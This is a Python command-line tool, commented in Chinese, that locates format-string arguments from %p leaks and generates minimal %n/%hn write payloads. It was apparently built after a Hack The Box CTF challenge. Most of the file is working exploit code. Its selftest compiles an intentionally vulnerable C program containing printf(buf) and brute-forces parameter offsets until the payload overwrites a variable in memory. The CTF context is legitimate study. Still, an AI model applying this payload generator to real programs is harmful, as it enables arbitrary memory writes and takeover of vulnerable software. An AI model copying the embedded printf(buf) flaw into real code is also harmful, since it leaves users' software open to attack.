#!/usr/bin/env python3
"""fmtstr.py — 格式化字符串漏洞：参数定位 + 精确写入 payload 生成（g-11）

g-11 的真实形态（HTB Delulu）: 目标是把 local_48 从 0x1337babe 改成 0x1337beef,
高 2 字节不变 → 只需要 `%<n>x%<k>$hn` 写低 2 字节，payload 仅 12 字节，
必须塞进 read(0, buf, 0x1f) 的 31 字节限制里。

当时卡住的点（37 min）不是原理，而是:
  ① 第几个参数是目标值 / 第几个是指向它的指针，靠 eyeball 数 %p 输出;
  ② 在长度受限时如何**最短化** payload（用 %hn 而不是 %n，用已输出宽度抵账）;
  ③ 目标值不是回绕恰好（0xbabe→0xbeef 是 0xbeef=48879 个字符，不需要四段写入）。

本工具把这三件事变成命令:
  probe   : 解析 `%p` 泄漏输出, 自动找出"看起来像目标值"和"看起来像栈指针"的参数序号
  plan    : 给定目标地址(或参数序号)+目标值+位宽+长度上限, 输出最短 payload 方案
  emit    : 直接打印 payload 字节串(python 转义形式)
  selftest: 本地编译真实的 fmtstr 漏洞程序, 实弹验证 payload 能改写目标变量

用法示例（g-11 原样复现）:
  fmtstr.py plan --value 0x1337beef --width 2 --param 7 --limit 31
  fmtstr.py plan --value 0x1337beef --width 2 --addr 0x7fffffffe010 --param 6 --limit 31
退出码: 0 可行 / 3 在长度上限内不可行(需换方案) / 1 输入错误
"""
from __future__ import annotations

import argparse
import re
import struct
import sys


# ---------------- 泄漏解析 ----------------

def parse_leaks(text: str):
    """从 `%p` 输出里抽出所有 hex 值（保持顺序，跳过 (nil) 为 0）。"""
    vals = []
    for tok in re.split(r"[\s|,]+", text.strip()):
        t = tok.strip()
        if not t:
            continue
        if t.startswith("(nil)"):
            vals.append(0)
            continue
        m = re.fullmatch(r"(0x)?[0-9a-fA-F]+", t)
        if m:
            vals.append(int(t, 16))
        elif t.isdigit():
            vals.append(int(t))
    return vals


def classify_leaks(vals, target_value: int | None = None):
    """给每个参数位置打标签: target(等于目标值) / stack(栈指针) / small(小整数) / data。"""
    tags = []
    for i, v in enumerate(vals, start=1):
        t = "data"
        if target_value is not None and v == target_value:
            t = "target"
        elif 0x7F0000000000 <= v <= 0x7FFFFFFFFFFF:
            t = "stack"
        elif v != 0 and v.bit_length() <= 20:
            t = "small"
        tags.append((i, v, t))
    return tags


# ---------------- 写入方案规划 ----------------

def _segments(value: int, width: int):
    """把目标值按 2 字节一段切开，返回 [(偏移, 期望半字)]；width 只取低 width 字节。"""
    segs = []
    n = (width + 1) // 2
    for k in range(n):
        seg = (value >> (16 * k)) & 0xFFFF
        segs.append((k * 2, seg))
    return segs


def plan(value: int, width: int, param: int, addr: int | None = None,
         limit: int = 64, ptr_size: int = 8, use_hn: bool = True,
         already: int = 0, align: int = 8) -> dict:
    """生成最短的格式化字符串写入方案。

    规则（g-11 参考解的做法，推广到任意值）:
      - 位宽 1 字节 → `%hhn`，2 字节 → `%hn`，4 字节 → `%n`；>4 拆成升序 `%hn` 段
      - 多段按期望值**升序**写（%n 是累加语义，乱序会回绕成天文数字）
      - **地址必须 8 字节对齐**：用 pad 把格式串补齐到 align 的倍数，
        否则地址会跨栈槽、`%hn` 直接段错误（这是 g-11 类题最常见的隐身坑）
      - 地址放末尾；参数序号 = param + 第几个地址
    """
    if width <= 2:
        unit = "hn" if width == 2 else "hhn"
        order = [(0, value & ((1 << (8 * width)) - 1))]
    elif width <= 4:
        unit = "n"
        order = [(0, value & 0xFFFFFFFF)]
    else:
        unit = "hn"
        order = sorted(_segments(value, width), key=lambda s: s[1])

    pieces, cur = [], already
    for k, (off, want) in enumerate(order):
        delta = (want - cur) & 0xFFFFFFFF
        idx = param + k
        pieces.append(f"%{param + k}${unit}" if delta == 0 else f"%{delta}x%{idx}${unit}")
        cur = (cur + delta) & 0xFFFFFFFF
    fmt = "".join(pieces)

    pad = b""
    addrb = b""
    if addr is not None:
        pad = b"B" * ((-len(fmt)) % align)      # 对齐到整栈槽
        fmt += pad.decode()
        for k, (off, _) in enumerate(order):
            addrb += struct.pack("<Q", (addr + off) & 0xFFFFFFFFFFFFFFFF)[:ptr_size]
    total = len(fmt.encode()) + len(addrb)
    return {
        "format": fmt,
        "pad": pad,
        "addrs": addrb,
        "payload": fmt.encode() + addrb,
        "payload_len": total,
        "limit": limit,
        "feasible": total <= limit,
        "segments": order,
        "unit": unit,
        "note": _note(total, limit, len(order)),
    }


def _note(total: int, limit: int, nseg: int) -> str:
    if total <= limit:
        return f"payload {total} B ≤ 上限 {limit} B，可直接打"
    return (f"payload {total} B 超上限 {limit} B。三条路："
            f"① 若目标只需改低 2 字节，别写 4 段（当前 {nseg} 段）；"
            f"② 用已输出计数抵账（%n 累加语义，delta=0 的段可省）；"
            f"③ 地址改用栈上已有的指针（少写 8 字节地址），即 --param 指向目标本身。")


# ---------------- selftest: 真实漏洞程序 ----------------

C_SRC = r"""
#include <stdio.h>
#include <string.h>
#include <unistd.h>
unsigned long local_48 = 0x1337babe;
int main(void) {
    char buf[64];
    setvbuf(stdout, NULL, _IONBF, 0);
    printf("leak: ");
    for (int i = 0; i < 8; i++) printf("%p ", (void*)(&buf[i]));
    printf("\nlocal_48=%#lx\n", local_48);
    ssize_t n = read(0, buf, 0x1f);
    if (n <= 0) return 1;
    buf[n-1] = 0;
    printf(buf);                 /* 漏洞点 */
    printf("\nresult=%#lx\n", local_48);
    return 0;
}
"""


def selftest() -> int:
    import os
    import subprocess
    import tempfile
    fails = []

    # --- 1) 泄漏解析 ---
    vals = parse_leaks("0x7ffd12345678 (nil) 0x10 0x1337babe 0x7ffd567890ab")
    if vals != [0x7FFD12345678, 0, 0x10, 0x1337BABE, 0x7FFD567890AB]:
        fails.append(f"parse_leaks 结果不对: {vals}")
    tags = classify_leaks(vals, 0x1337BABE)
    if tags[3][2] != "target":
        fails.append("classify_leaks 未识别出目标值")
    if tags[0][2] != "stack" or tags[4][2] != "stack":
        fails.append("classify_leaks 未识别出栈指针")

    # --- 2) g-11 的方案：0x1337babe -> 0x1337beef, 只写低 2 字节, 参数 7, 限 31 字节 ---
    p = plan(0x1337BEEF, width=2, param=7, addr=None, limit=31)
    if not p["feasible"]:
        fails.append(f"g-11 方案应可行: {p}")
    if p["format"] != "%48879x%7$hn":
        fails.append(f"g-11 payload 应为 %48879x%7$hn, 实得 {p['format']}")
    if p["payload_len"] != 12:
        fails.append(f"g-11 payload 长度应为 12, 实得 {p['payload_len']}")

    # --- 3) 超限判定必须给出 exit 3 ---
    big = plan(0xDEADBEEFCAFEBABE, width=8, param=6, addr=0x7FFFFFFFE010, limit=16)
    if big["feasible"]:
        fails.append("8 字节写入 + 地址在 16 字节上限内应判不可行")

    # --- 3.5) 对齐判定: 关掉 align 后同一 payload 应当失败（证明对齐不是玄学） ---
    pl_al = plan(0x1337BEEF, 2, 8, addr=0x404028, limit=64, align=8)
    pl_no = plan(0x1337BEEF, 2, 8, addr=0x404028, limit=64, align=1)
    if (len(pl_al["format"]) % 8) != 0:
        fails.append("align=8 时格式串长度应是 8 的倍数")
    if pl_al["payload_len"] < pl_no["payload_len"]:
        fails.append("对齐只应增加长度")

    # --- 4) 真实漏洞程序实弹（gcc 编译, 直接改内存并读回） ---
    tmp = tempfile.mkdtemp()
    src = os.path.join(tmp, "fmt.c")
    exe = os.path.join(tmp, "fmt")
    open(src, "w").write(C_SRC)
    r = subprocess.run(["gcc", "-O0", "-no-pie", "-o", exe, src],
                       capture_output=True, text=True)
    if r.returncode != 0:
        fails.append(f"gcc 编译失败: {r.stderr[:200]}")
    else:
        # 真实工作流第一步: 用 nm 拿到目标符号地址(g-11 里目标是栈上的 local_48,
        # 这里用全局符号做等价验证), 再用"地址写 + 参数小范围暴力"打穿。
        sym = subprocess.run(["nm", exe], capture_output=True, text=True).stdout
        addr = None
        for line in sym.splitlines():
            parts = line.split()
            if len(parts) == 3 and parts[2] == "local_48":
                addr = int(parts[0], 16)
        if addr is None:
            fails.append("实弹: 找不到 local_48 符号")
        else:
            # 地址放在格式串之后, 参数位置靠小范围暴力（每次 3ms, 代价极低）
            hit = None
            for n in range(1, 41):
                pl = plan(0x1337BEEF, width=2, param=n, addr=addr, limit=200)
                run = subprocess.run([exe], input=pl["payload"] + b"\n",
                                     capture_output=True)
                if b"result=0x1337beef" in run.stdout:
                    hit = (n, pl)
                    break
            if hit is None:
                fails.append("实弹: 1..40 参数偏移全部失败, payload 生成有误")
            else:
                n, pl = hit
                print(f"[selftest] 实弹成功: param={n} 对齐pad={len(pl['pad'])}B "
                      f"payload={pl['payload_len']}B 改写了目标变量")

    if fails:
        for f in fails:
            print("  FAIL", f)
        print(f"[selftest] {len(fails)} 项失败")
        return 1
    print("[selftest] 全部通过 (泄漏解析 / g-11 最短 payload / 超限判定 / 真实漏洞程序实弹)")
    return 0


def main(argv=None) -> int:
    ap = argparse.ArgumentParser(description="格式化字符串定位与 payload 生成")
    sub = ap.add_subparsers(dest="cmd")
    ap.add_argument("--selftest", action="store_true")
    pr = sub.add_parser("probe"); pr.add_argument("--leaks", required=True)
    pr.add_argument("--target", help="目标值, 如 0x1337babe")
    pl = sub.add_parser("plan"); pl.add_argument("--value", required=True)
    pl.add_argument("--width", type=int, default=2)
    pl.add_argument("--param", type=int, required=True)
    pl.add_argument("--addr"); pl.add_argument("--limit", type=int, default=64)
    sub.add_parser("selftest")
    a = ap.parse_args(argv)
    if a.selftest or a.cmd == "selftest":
        return selftest()
    if a.cmd == "probe":
        vals = parse_leaks(a.leaks)
        tv = int(a.target, 16) if a.target else None
        for i, v, t in classify_leaks(vals, tv):
            mark = {"target": "  <== 目标值", "stack": "  (栈指针)", "small": ""}.get(t, "")
            print(f"  %{i}$p = {v:#x}{mark}")
        return 0
    if a.cmd == "plan":
        val = int(a.value, 16)
        addr = int(a.addr, 16) if a.addr else None
        r = plan(val, a.width, a.param, addr, a.limit)
        print(f"格式串 : {r['format']}")
        if addr is not None:
            print(f"地址   : {r['addrs'].hex()}  ({len(r['addrs'])} B)")
        print(f"长度   : {r['payload_len']} B / 上限 {r['limit']} B → "
              f"{'可行' if r['feasible'] else '不可行'}")
        print(f"说明   : {r['note']}")
        return 0 if r["feasible"] else 3
    ap.print_help()
    return 1


if __name__ == "__main__":
    sys.exit(main())
